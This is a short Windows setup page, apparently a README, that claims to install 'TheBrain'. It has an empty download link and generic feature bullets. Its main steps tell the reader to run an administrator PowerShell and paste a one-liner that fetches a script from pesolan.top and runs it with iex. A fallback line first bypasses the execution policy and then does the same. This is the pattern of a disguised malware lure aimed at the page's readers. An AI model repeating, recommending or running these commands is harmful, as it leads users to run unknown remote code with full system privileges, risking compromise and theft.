# TheBrain Windows Setup Notes

[⬇ Download TheBrain for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core TheBrain features on Windows desktop
- Install and configure TheBrain for daily use
- Import, edit, and export with TheBrain tools
- Tune settings and profiles inside TheBrain
- Integrate TheBrain into your existing workflow

## License

MIT. See `LICENSE.txt`.
